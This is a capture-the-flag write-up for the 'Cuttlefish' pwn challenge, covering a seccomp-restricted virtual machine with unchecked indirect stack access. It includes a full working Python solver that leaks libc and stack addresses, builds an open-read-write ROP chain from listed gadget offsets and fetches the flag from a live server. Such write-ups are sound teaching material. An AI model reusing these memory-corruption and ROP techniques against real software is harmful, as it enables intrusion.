# Cuttlefish (100, devjr)

**Category:** Pwn (VM, seccomp, stack OOB, ROP)

**Flag:**

```
BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}
```

**Solver:** [`solve/solve_cuttlefish.py`](solve/solve_cuttlefish.py) (re-run to verify against the live server)

---

## 1. The task

```
A small virtual machine runs whatever program you feed it.
Read the flag from /flag.txt on the server.
nc 20.207.193.56 9103
```

The handout ([`challenge/cuttlefish-handout.tar.gz`](challenge/cuttlefish-handout.tar.gz)) contains `cuttlefish`
(14,400 bytes, stripped, PIE, Full RELRO, stack canary, NX) and the
exact runtime used by the server — `libc.so.6` (2,220,400 bytes) and
`ld-linux-x86-64.so.2`. All offsets below were taken from the
**shipped libc**, not the system libc — gadget offsets differ
between the two.

## 2. `main` and seccomp

`main` (`0x14c3`): `setvbuf` (unbuffered), `malloc(0x800)`,
`alarm(60)`, then `seccomp_init(SCMP_ACT_KILL)` and
`seccomp_rule_add(..., ALLOW, syscall, arg_cnt=0)`. With
`arg_cnt=0` there is no argument checking at all:

| № | Syscall | № | Syscall |
|---|---------|---|---------|
| 0 | `read` | 5 | `fstat` |
| 1 | `write` | 8 | `lseek` |
| 2 | `open` | 9 | `mmap` |
| 3 | `close` | 11 | `munmap` |
| 15 | `rt_sigreturn` | 12 | `brk` |
| 60 | `exit` | 231 | `exit_group` |
| 257 | `openat` | 262 | `newfstatat` |

There is no `execve`. The flag therefore has to be read with the
`openat` + `read` + `write` syscalls, not via `system()`/`execve()`.

Then a 4-byte little-endian length is read (`1..0x800`, otherwise
`bad length`), the program is read, `ink loaded. running.` is
printed, the VM (`0x1250`) runs, and finally `done.`

## 3. The VM and the opcode table

VM frame is `0x158` bytes:

```
rsp+0x00 .. rsp+0x38   regs[0..7]      (8 x qword)
rsp+0x40 .. rsp+0x13f  mem[0..31]      (32 x qword, zero-initialised)
rsp+0x148               stack canary
rsp+0x158               saved rbx
rsp+0x160               saved rbp
rsp+0x168               saved r12
rsp+0x170               saved r13
rsp+0x178               return address (0x1761 inside main)
```

Dispatch: if `opcode - 0x10` exceeds `0x31`, halt. The jump table
lives in `.rodata` at `0x2004`.

| Opcode | Length | Meaning |
|--------|--------|---------|
| `0x10` | 10 | `LOAD_IMM reg, imm64` |
| `0x11` | 3 | `MOV dst, src` |
| `0x12` | 3 | `ADD dst, src` |
| `0x13` | 3 | `SUB dst, src` |
| `0x14` | 3 | `XOR dst, src` |
| `0x15–0x1f` | — | halt |
| `0x20` | 3 | `LOAD reg, mem[idx & 0x1f]` |
| `0x21` | 3 | `STORE mem[idx & 0x1f], reg` |
| `0x22–0x2f` | — | halt |
| `0x30` | 3 | `LOAD_IND dst, src` — `regs[dst] = mem[regs[src]]` |
| `0x31` | 3 | `STORE_IND idx_reg, val_reg` — `mem[regs[idx_reg]] = regs[val_reg]` |
| `0x32–0x3f` | — | halt |
| `0x40` | 2 | `WRITE reg` — `write(1, &regs[reg], 8)` |
| `0x41` | 2 | `READ reg` — `read(0, &regs[reg], 8)` |

There are no conditional jumps, `mul`, `div` or `shift` — all
computation is done with `LOAD_IMM` + `ADD`/`SUB`/`XOR`.

## 4. The vulnerability: unbounded indirect access

`LOAD_IND` / `STORE_IND` access `rsp + 0x40 + regs[src]*8`.
`regs[src]` is **neither masked nor bounds-checked**, so stack
memory beyond `mem[0..31]` can be read and written:

| idx | Address | What it is |
|-----|---------|------------|
| 33 | `rsp+0x148` | VM canary |
| 35 | `rsp+0x158` | saved `rbx` |
| 36 | `rsp+0x160` | saved `rbp` |
| 37 | `rsp+0x168` | saved `r12` — an `argv` pointer with the shipped libc |
| 38 | `rsp+0x170` | saved `r13` |
| 39 | `rsp+0x178` | **VM return address** (`PIE + 0x1761`) |
| 40 | `rsp+0x180` | start of the `main` stack frame |
| 41 | `rsp+0x188` | `main` canary |
| 45 | `rsp+0x1e8` | `main` return address — the `__libc_start_main` helper inside libc (`libc + 0x29d90`) |

Without touching the canary, overwriting only `idx 39` and above
is enough: the VM canary check passes, and `ret` then goes to the
address we wrote.

## 5. Leaks and bases

Everything happens inside a single program (there are no conditional
jumps, so all computation is sequential and done in registers):

```python
# r4 = libc base:  idx 45 leak - 0x29d90
imm(0, 45); load_ind(1, 0); imm(2, 0x29D90); sub(1, 2); mov(4, 1)
# r5 = rsp_vm:     idx 37 leak (argv ptr) - 0x2B8   (remote; see 7.2)
imm(0, 37); load_ind(1, 0); imm(2, 0x2B8);  sub(1, 2); mov(5, 1)
# r6 = path ptr = rsp_vm + 0x40  (mem[0])
# r7 = buf  ptr = rsp_vm + 0x50  (mem[2])
```

`0x29d90` is the instruction right after `call rax` (the call to
`main`) in the `__libc_start_main` helper (`0x29d10`) of the shipped
libc. It was measured under GDB with the shipped loader plus a stub
`libseccomp`, and confirmed against the remote leak (values ending
in `...29d90`).

## 6. The ROP chain

`"/flag.txt\0"` is written to `mem[0]`/`mem[1]` (two qwords).
The buffer is `mem[2]` (`rsp_vm+0x50`). The chain is written
starting at `idx 39`, up to `idx 93`:

| Step | Syscall | Note |
|------|---------|------|
| `close(3)`, `close(4)`, `close(5)`, `close(6)` | 3 | `openat` must always return fd 3 (see 7.1) |
| `openat(AT_FDCWD=-100, path, 0)` | 257 | `rsi = r6` |
| `read(3, buf, 0x100)` | 0 | `rsi = r7` |
| `write(1, buf, 0x100)` | 1 | |
| `exit(0)` | 60 | avoid returning to `main` and its canary check |

Shipped-libc gadgets:

| Gadget | Offset |
|--------|--------|
| `pop rdi; ret` | `0x2a3e5` |
| `pop rsi; ret` | `0x2be51` |
| `pop rdx; pop r12; ret` | `0x11f277` (no bare `pop rdx; ret` exists) |
| `pop rax; ret` | `0x45e40` |
| `syscall; ret` | `0x91206` |

Every gadget value is computed inside the VM as `libc_base + offset`
and written into a stack slot with `STORE_IND`.

## 7. Two problems encountered, and how they were found

1. **The fd number.** The first chain assumed `read(3, ...)`.
   Locally this is correct (only fds 0, 1, 2 are open), but on the
   remote server the listening socket occupied `fd 3`: `openat`
   returned `fd 4`, `read(3)` blocked on the socket, and the
   process hung until `alarm(60)`. Fix: `close(3..6)` at the start
   of the chain — afterwards `openat` returns the lowest free fd, 3.
2. **The stack delta.** Measured locally (via the loader,
   `argc=4`), `rsp_vm = argv_ptr - 0x2b0`. On the remote, `0x2b0`
   put the path pointer 8 bytes too low and `openat` failed. A
   diagnostic program that `write`s the path string showed
   `"/flag.tx"` shifted by 8 bytes at `delta = 0x2c0`, so the
   correct delta is `0x2b8`. Retrying with `0x2b8` returned the flag.

Local confirmation: shipped loader + a stub `libseccomp.so.2`
(seccomp functions as no-ops) + shipped libc, reading
`/tmp/fakeflag` (`flag{local_test_12345}` printed). On the remote
the real seccomp filter runs — but `close/openat/read/write/exit`
are all on the allowed-syscall list.

## 8. Flag and usage

```
BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}
```

```bash
python3 solve/solve_cuttlefish.py
# BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}
```

## 9. Full solver ([`solve/solve_cuttlefish.py`](solve/solve_cuttlefish.py))

```python
#!/usr/bin/env python3
"""Cuttlefish VM exploit.

VM opcode 0x30 (load_ind) / 0x31 (store_ind) use regs[src] as an
unchecked index into rsp+0x40+idx*8, so indices 33..93 reach the
canary, saved registers, return address and the caller's stack.
The program leaks libc base (idx 45, return addr - 0x29d90) and a
stack pointer (idx 37, argv ptr - 0x2b8 on the remote), builds a
ROP chain on the stack (starting at idx 39 = VM return address),
then returns into it. Seccomp allows close/openat/read/write/exit.
fd 3..6 are closed first so openat("/flag.txt") deterministically
returns fd 3.
"""
import re
import socket
import struct

HOST, PORT = "20.207.193.56", 9103

def imm(r, v): return bytes([0x10, r]) + struct.pack("<Q", v & ((1 << 64) - 1))
def mov(d, s): return bytes([0x11, d, s])
def add(d, s): return bytes([0x12, d, s])
def sub(d, s): return bytes([0x13, d, s])
def load_ind(d, s): return bytes([0x30, d, s])
def store_ind(ir, vr): return bytes([0x31, ir, vr])
def halt(): return bytes([0x15])

POP_RDI, POP_RSI, POP_RDX_R12, POP_RAX, SYSCALL_RET = 0x2A3E5, 0x2BE51, 0x11F277, 0x45E40, 0x91206

def build():
    prog = b""
    # r4 = libc base, r5 = rsp_vm, r6 = path ptr (mem[0]), r7 = buf ptr (mem[2])
    prog += imm(0, 45); prog += load_ind(1, 0); prog += imm(2, 0x29D90); prog += sub(1, 2); prog += mov(4, 1)
    prog += imm(0, 37); prog += load_ind(1, 0); prog += imm(2, 0x2B8); prog += sub(1, 2); prog += mov(5, 1)
    prog += mov(6, 5); prog += imm(2, 0x40); prog += add(6, 2)
    prog += mov(7, 5); prog += imm(2, 0x50); prog += add(7, 2)
    for idx, q in [(0, struct.unpack("<Q", b"/flag.tx")[0]),
                   (1, struct.unpack("<Q", b"t\x00\x00\x00\x00\x00\x00\x00")[0])]:
        prog += imm(0, idx); prog += imm(1, q); prog += store_ind(0, 1)

    idx = 39
    def eg(off):
        nonlocal idx, prog
        prog += imm(0, idx); prog += mov(1, 4); prog += imm(2, off); prog += add(1, 2); prog += store_ind(0, 1); idx += 1
    def ei(v):
        nonlocal idx, prog
        prog += imm(0, idx); prog += imm(1, v); prog += store_ind(0, 1); idx += 1
    def er(r):
        nonlocal idx, prog
        prog += imm(0, idx); prog += mov(1, r); prog += store_ind(0, 1); idx += 1

    for fd in (3, 4, 5, 6):  # make openat return fd 3
        eg(POP_RDI); ei(fd); eg(POP_RAX); ei(3); eg(SYSCALL_RET)
    eg(POP_RDI); ei(-100); eg(POP_RSI); er(6); eg(POP_RDX_R12); ei(0); ei(0)
    eg(POP_RAX); ei(257); eg(SYSCALL_RET)                      # openat
    eg(POP_RDI); ei(3); eg(POP_RSI); er(7); eg(POP_RDX_R12); ei(0x100); ei(0)
    eg(POP_RAX); ei(0); eg(SYSCALL_RET)                         # read
    eg(POP_RDI); ei(1); eg(POP_RSI); er(7); eg(POP_RDX_R12); ei(0x100); ei(0)
    eg(POP_RAX); ei(1); eg(SYSCALL_RET)                         # write
    eg(POP_RAX); ei(60); eg(POP_RDI); ei(0); eg(SYSCALL_RET)     # exit
    prog += halt()
    return prog

def main():
    prog = build()
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        s.settimeout(10)
        s.sendall(struct.pack("<I", len(prog)) + prog)
        data = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            data += chunk
    m = re.search(rb"[A-Za-z0-9_]+\{[^}]*\}", data)
    print(m.group(0).decode() if m else data[:500])

if __name__ == "__main__":
    main()
```
